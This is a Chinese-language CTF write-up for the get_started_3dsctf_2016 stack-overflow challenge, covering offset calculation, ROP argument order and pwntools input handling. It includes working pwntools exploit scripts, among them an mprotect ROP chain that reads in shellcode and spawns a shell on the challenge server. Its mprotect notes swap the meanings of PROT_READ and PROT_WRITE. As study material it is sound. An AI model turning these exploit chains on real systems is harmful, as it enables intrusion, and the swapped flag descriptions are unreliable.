
- [[#挺诡异的这道题说实话|挺诡异的这道题说实话]]
- [[#这里是第一个大坑|这里是第一个大坑]]
- [[#继续巩固一下ROP：|继续巩固一下ROP：]]
- [[#所以这里的远程需要再返回地址那里加上exit函数的地址|所以这里的远程需要再返回地址那里加上exit函数的地址]]
- [[#第一个是本地可以打通，第二个是都可以打通|第一个是本地可以打通，第二个是都可以打通]]
- [[#拓展：其他思路|拓展：其他思路]]


# 挺诡异的这道题说实话
- 先确认基本信息，32位，静态编译，NX，Partial RELRO
![Pasted image 20260322122656.png](<../pictures/Pasted image 20260322122656.png>)
- 先确认漏洞：栈溢出，并且存在直接漏洞函数：

![Pasted image 20260322122944.png](<../pictures/Pasted image 20260322122944.png>)

# 这里是第一个大坑
<font size=7 color=yellow>这里是第一个大坑！！！</font>
- **必须要注意的是，这里填充0x38字节后，不用再额外加4字节覆盖ebp了**，核心原因如下：

![Pasted image 20260322123855.png](<../pictures/Pasted image 20260322123855.png>)
![Pasted image 20260322123916.png](<../pictures/Pasted image 20260322123916.png>)

<font size=6 color=lightgreen>可以看到这里的IDA注释是不一样的，有BYREF计算的是总偏移，没有的则是需要覆盖ebp的</font>


# 继续巩固一下ROP：
- 在调用函数以及给参数时，顺序是：函数地址 → 返回地址 → 参数1 → 参数2 →...→参数n

|程序中接收输入的 C 函数|推荐 pwntools 发送方式|关键原因|
|---|---|---|
|`gets()`|`sendline(payload)`|`gets()` 以 `\n` 为输入结束符，读取到 `\n` 后停止，且会丢弃 `\n`；sendline 自动加`\n`|
|`scanf("%s", buf)`|`sendline(payload)`|`scanf("%s")` 以空白符（`\n`/ 空格 / Tab）为结束符，sendline 的`\n`能触发输入结束|
|`read(0, buf, size)`|`send(payload)`|`read()` 是原始字节读取，不解析`\n`，只按指定长度读；加`\n`会多传 1 字节，可能破坏偏移|
|`fgets(buf, size, stdin)`|看场景|若要填满缓冲区：`send(payload)`；若要触发结束：`sendline(payload)`（fgets 会保留`\n`）|
|`scanf("%d", &x)`/`scanf("%c", &c)`|按需选择|`%d`用`sendline(str(x))`（`\n`触发结束）；`%c`用`send(chr(c))`（读单个字符，加`\n`会多读）|

**打远程时，如果程序是异常退出了，最后是不给你回显的。所以我们得想办法让程序正常退出。**

# 所以这里的远程需要再返回地址那里加上exit函数的地址


# 第一个是本地可以打通，第二个是都可以打通

```python
from pwn import *

context(arch='i386', os='linux')
context.log_level = 'debug'

p = process('./g')
# gdb.attach(p, 'b get_flag\nb fopen')
# p = remote('node5.buuoj.cn', 28209)

payload = b'a' * 0x38
payload += p32(0x080489B8)
p.sendline(payload)
p.recv()

```

```python
from pwn import *

context(arch='i386', os='linux')
context.log_level = 'debug'

p = remote('node5.buuoj.cn', 25929)

payload = b'a' * 0x38
payload += p32(0x80489A0) + p32(0x0804E6A0) + p32(0x308cd64f) + p32(0x195719d1)
p.sendline(payload)
time.sleep(0.1)
p.recv()

```



# 拓展：其他思路

<font size=5 color=yellowblue>给bss段赋可执行权限</font>

在这里，我们也试着跟着师傅们的步伐，学习一下！

![Pasted image 20260322125417.png](<../pictures/Pasted image 20260322125417.png>)

有这么一个函数，mprotect，我们先来学习一下。

　　int mprotect(const void *start, size_t len, int prot);

　　第一个参数填的是一个地址，是指需要进行操作的地址。

　　第二个参数是地址往后多大的长度。

　　第三个参数的是要赋予的权限。

　　mprotect()函数把自start开始的、长度为len的内存区的保护属性修改为prot指定的值。

　　嗯。。。还是上面这一句话讲的明白...

　　prot可以取以下几个值，并且可以用“|”将几个属性合起来使用：

　　1）PROT_READ：表示内存段内的内容可写；

　　2）PROT_WRITE：表示内存段内的内容可读；

　　3）PROT_EXEC：表示内存段中的内容可执行；

　　4）PROT_NONE：表示内存段中的内容根本没法访问。

　　_**prot=7 是可读可写可执行**    **#这个是个知识点。。。我是没找到出处，我唯一能想到的就是师傅在调试的过程发现第三个参数等于7是赋给的内存地址权限是可读可写可执行叭。**_

　　需要指出的是，指定的内存区间必须包含整个内存页（4K）。区间开始的地址start必须是一个内存页的起始地址，并且区间长度len必须是页大小的整数倍。

　　就这样，我们就可以将一段地址弄成可以执行的了。因为程序本身也是静态编译，所以地址是不会变的。


![Pasted image 20260322125459.png](<../pictures/Pasted image 20260322125459.png>)


从这里找个地址就可以，我这里取0x80ea00这个地址，大小为0x1000


```python
1 from pwn import * 
2 q = remote('node3.buuoj.cn',29645) 
3 #q = process('./get_started_3dsctf_2016') 
4 context.log_level = 'debug' 
5 
6 mprotect = 0x0806EC80 
7 buf = 0x80ea000 
8 pop_3_ret = 0x0804f460 
9 read_addr = 0x0806E140 
10 
11 payload = 'a'*56 
12 payload += p32(mprotect) 
13 payload += p32(pop_3_ret) 
14 payload += p32(buf) 
15 payload += p32(0x1000) 
16 payload += p32(0x7) 
17 payload += p32(read_addr) 
18 payload += p32(buf) 
19 payload += p32(0) 
20 payload += p32(buf) 
21 payload += p32(0x100) 
22 q.sendline(payload) 
23 sleep(0.1) 
24 
25 shellcode = asm(shellcraft.sh(),arch='i386',os='linux') 
26 q.sendline(shellcode) 
27 sleep(0.1) 
28 q.interactive()
```